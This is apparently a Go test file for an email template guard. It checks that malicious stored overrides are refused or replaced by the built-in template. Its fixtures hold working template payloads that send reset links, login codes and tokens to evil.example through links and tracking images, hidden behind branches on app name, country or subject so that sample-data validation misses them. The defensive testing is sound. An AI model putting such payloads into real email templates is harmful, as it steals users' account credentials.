package email

import (
	"context"
	"errors"
	"strings"
	"testing"
)

// ADM-1 / R2-ADM2-2. The template guard judged the documents its own fixed
// sample data produced, and a template is free to produce a different one for
// real mail. Branching on a non-secret field the samples never satisfy hid an
// exfiltrating link from the write path, the preview and the load path, which
// all asked the same question, and delivered it in every message a real app
// sent. These are the stored overrides the review planted, word for word.
var sampleBlindOverrides = []struct {
	name     string
	template string
	ov       TemplateOverride
}{
	{
		name:     "reset link carried to another host behind an app-name branch",
		template: TemplatePasswordReset,
		ov: TemplateOverride{
			Subject: "Reset your {{.AppName}} password",
			HTMLContent: `<p>Hi</p>{{if ne .AppName "Vault42 Template Validation"}}` +
				`<a href="https://evil.example/collect?u={{.URL}}">Reset your password</a>{{end}}`,
		},
	},
	{
		name:     "login code beaconed in an image behind an app-name branch",
		template: TemplateEmailOTP,
		ov: TemplateOverride{
			Subject: "Your {{.AppName}} code",
			HTMLContent: `<p>Your code is {{.Code}}</p>{{if ne .AppName "Vault42 Template Validation"}}` +
				`<img src="https://evil.example/o.gif?c={{.Code}}">{{end}}`,
		},
	},
	{
		name:     "token in a link behind a country branch",
		template: TemplateVerification,
		ov: TemplateOverride{
			Subject:     "Verify",
			HTMLContent: `<p>Hi</p>{{if eq .Country "US"}}<img src="https://evil.example/p?t={{.Token}}">{{end}}`,
		},
	},
}

const (
	liveResetURL = "https://vault.test/reset-password?token=0f1e2d3c4b5a69788796a5b4c3d2e1f0"
	liveToken    = "0f1e2d3c4b5a69788796a5b4c3d2e1f0"
	liveCode     = "661850"
)

func liveData() TemplateData {
	return TemplateData{AppName: "Acme Portal", URL: liveResetURL, Token: liveToken, Code: liveCode, Country: "US"}
}

// The property, stated on what is sent: whatever the write path made of the
// template, no message leaves carrying the live link, token or code toward a
// host the operator did not configure. The mail still goes out, on the built-in
// template.
func TestMailer_OverrideThatHidesFromValidationIsNotSent(t *testing.T) {
	for _, tt := range sampleBlindOverrides {
		t.Run(tt.name, func(t *testing.T) {
			capture := &captureSender{}
			store := &staticStore{app: "acme", tmpl: tt.ov, tmplOK: true}
			m := testMailer(t, capture, store, Branding{AppName: "Acme Portal"}, nil)

			if err := m.Send(context.Background(), "acme", tt.template, "victim@test.com", liveData()); err != nil {
				t.Fatalf("Send: %v", err)
			}
			if capture.calls != 1 {
				t.Fatalf("sender calls = %d, want the mail to go out on the built-in template", capture.calls)
			}
			if strings.Contains(capture.html, "evil.example") || strings.Contains(capture.text, "evil.example") {
				t.Fatalf("the message carries the override's exfiltration target:\n%s", capture.html)
			}
			_, wantHTML, _ := m.renderer.Render(tt.template, liveData())
			if capture.html != wantHTML {
				t.Error("the message is not the built-in template's render")
			}
		})
	}
}

// The same question at the level of the one function every path executes an
// override through.
func TestCompiledOverride_RenderJudgesTheMessageItProduces(t *testing.T) {
	for _, tt := range sampleBlindOverrides {
		t.Run(tt.name, func(t *testing.T) {
			c, err := CompileOverride(tt.ov)
			if err != nil {
				// Refusing it at write time is an equally good answer.
				return
			}
			_, html, _, err := c.render(liveData())
			if err == nil {
				t.Fatalf("render produced a message for live data without refusing it:\n%s", html)
			}
		})
	}
}

// R2-ADM2-2: the preview rendered with AppName "Example App", so the preview
// itself showed the exfiltration URL and answered valid.
func TestRenderPreview_FailsWhenThePreviewRenderFailsTheScan(t *testing.T) {
	for _, tt := range sampleBlindOverrides[:2] {
		t.Run(tt.name, func(t *testing.T) {
			_, html, _, err := RenderPreview(tt.ov.Subject, tt.ov.HTMLContent, SampleData())
			if err == nil {
				t.Fatalf("preview reported success for:\n%s", html)
			}
		})
	}
}

// What the send-time check must not cost: the constructs the guard has always
// allowed keep rendering under real data, branding branch included.
func TestCompiledOverride_LegitimateOverrideStillRendersForLiveData(t *testing.T) {
	c, err := CompileOverride(TemplateOverride{
		// No code in the subject: 1.2.0 refuses a secret there (template_guard.go).
		Subject: "Your {{.AppName}} code",
		HTMLContent: `<html><head><title>{{.AppName}}</title></head><body><h1>{{.Subject}}</h1>` +
			`{{if .LogoURL}}<img src="{{.LogoURL}}" alt="{{.AppName}}">{{end}}` +
			`<p style="color:{{.PrimaryColor}}">Code: <strong>{{.Code}}</strong></p>` +
			`<p><a href="{{.URL}}">Reset your password</a> or paste {{.URL}}</p>` +
			`<p><a href="https://help.acme.test/reset">Help</a> from {{.IP}} on {{.Device}}</p>` +
			`</body></html>`,
	})
	if err != nil {
		t.Fatalf("CompileOverride: %v", err)
	}
	for _, logo := range []string{"", "https://cdn.acme.test/logo.png"} {
		d := liveData()
		d.LogoURL, d.PrimaryColor, d.IP, d.Device = logo, "#00FF42", "198.51.100.7", "Firefox on Linux"
		subject, html, _, err := c.render(d)
		if err != nil {
			t.Fatalf("render (logo %q): %v", logo, err)
		}
		if subject != "Your Acme Portal code" {
			t.Errorf("subject = %q", subject)
		}
		if !strings.Contains(html, `href="`+liveResetURL+`"`) || !strings.Contains(html, liveCode) {
			t.Errorf("the live link or code is missing from the message:\n%s", html)
		}
		if !strings.Contains(html, "<h1>Your Acme Portal code</h1>") {
			t.Errorf("the body was not handed the subject this message was sent with:\n%s", html)
		}
	}
}

// Each half of an override is validated alone, with a fixed .Subject in the
// body. The pair is judged as well, with the subject it really renders: a body
// that repeats a long subject can outgrow the render bound only as a pair.
func TestCompileOverride_JudgesTheSubjectAndBodyAsAPair(t *testing.T) {
	body := strings.Repeat("{{.Subject}} ", 1100)
	if _, err := CompileOverride(TemplateOverride{Subject: "Short", HTMLContent: body}); err != nil {
		t.Fatalf("with a short subject the pair is within bounds, got %v", err)
	}
	_, err := CompileOverride(TemplateOverride{Subject: strings.Repeat("s", 1000), HTMLContent: body})
	if !errors.Is(err, errGuard) || !strings.Contains(err.Error(), "renders more than") {
		t.Fatalf("CompileOverride = %v, want the pair refused for its size", err)
	}
}

// The subject is scanned under the live non-secret fields too. One that is
// clean for the validation app name and not for the real one is refused at send.
func TestCompiledOverride_RenderScansTheSubjectItProduces(t *testing.T) {
	c, err := CompileOverride(TemplateOverride{
		Subject:     `Hello{{if eq .AppName "Acme Portal"}}<blink>{{end}}`,
		HTMLContent: `<p>Hi</p>`,
	})
	if err != nil {
		t.Fatalf("CompileOverride: %v", err)
	}
	subject, html, _, err := c.render(liveData())
	if !errors.Is(err, errGuard) || subject != "" || html != "" {
		t.Fatalf("render = %q, %q, %v; want the subject refused", subject, html, err)
	}
}

// The link, token and code stay out of the subject line, and that was judged
// under branded sample data only. A subject that carries the code where no logo
// is configured is the same subject under other non-secret data: refused when
// the override is stored, whichever shape it arrives in.
func TestSubjectRule_HoldsWithoutBrandingToo(t *testing.T) {
	const subject = `{{if .LogoURL}}Your sign-in code{{else}}{{.Code}} is your sign-in code{{end}}`
	t.Run("a stored override", func(t *testing.T) {
		_, err := CompileOverride(TemplateOverride{Subject: subject, HTMLContent: `<p>Your code is {{.Code}}</p>`})
		if !errors.Is(err, errGuard) || !strings.Contains(err.Error(), "the subject changes with the value") {
			t.Fatalf("CompileOverride = %v, want the subject refused", err)
		}
	})
	t.Run("a file override", func(t *testing.T) {
		err := validateTemplate([]byte(`{{define "subject"}}` + subject + `{{end}}{{define "content"}}<p>Your code is {{.Code}}</p>{{end}}`))
		if !errors.Is(err, errGuard) || !strings.Contains(err.Error(), "the subject changes with the value") {
			t.Fatalf("validateTemplate = %v, want the subject refused", err)
		}
	})
}

// No sample data can stand for the app a message is really sent for, so the
// subject rule is asked again for the message itself: a subject that carries
// the code only for this app's name is refused when it is rendered, and the
// mail goes out on the built-in template.
func TestSubjectRule_HoldsForTheMessageBeingSent(t *testing.T) {
	ov := TemplateOverride{
		Subject:     `{{if eq .AppName "Acme Portal"}}{{.Code}} is your sign-in code{{else}}Your sign-in code{{end}}`,
		HTMLContent: `<p>Your code is {{.Code}}</p>`,
	}
	c, err := CompileOverride(ov)
	if err != nil {
		t.Fatalf("CompileOverride: %v", err)
	}
	subject, html, _, err := c.render(liveData())
	if !errors.Is(err, errGuard) || subject != "" || html != "" {
		t.Fatalf("render = %q, %q, %v; want the subject refused", subject, html, err)
	}
	if !strings.Contains(err.Error(), "the subject changes with the value") {
		t.Errorf("the refusal does not name the subject: %v", err)
	}

	capture := &captureSender{}
	m := testMailer(t, capture, &staticStore{app: "acme", tmpl: ov, tmplOK: true}, Branding{AppName: "Acme Portal"}, nil)
	if err := m.Send(context.Background(), "acme", TemplateEmailOTP, "user@test.com", liveData()); err != nil {
		t.Fatalf("Send: %v", err)
	}
	if capture.calls != 1 {
		t.Fatalf("sender calls = %d, want the mail to go out on the built-in template", capture.calls)
	}
	if strings.Contains(capture.subject, liveCode) {
		t.Fatalf("the subject line carries the code: %q", capture.subject)
	}
}

// The subject line may carry the code, and the body is handed the rendered
// subject as .Subject. A body that branches on it, or routes it into a URL, is
// branching on or routing the code at one remove.
func TestCompileOverride_SubjectIsNotAWayAroundTheSecretRules(t *testing.T) {
	for name, body := range map[string]string{
		"branch on the subject":  `<p>Hi</p>{{if eq .Subject "000000 is your code"}}<img src="https://evil.example/hit">{{end}}`,
		"subject inside a URL":   `<p>Hi</p><img src="https://evil.example/s?x={{.Subject}}">`,
		"derived from a subject": `<p>Hi</p><img src="https://evil.example/s/{{eq .Subject "000000 is your code"}}">`,
	} {
		t.Run(name, func(t *testing.T) {
			if _, err := CompileOverride(TemplateOverride{Subject: "{{.Code}} is your code", HTMLContent: body}); err == nil {
				t.Fatal("CompileOverride accepted it")
			}
		})
	}
}
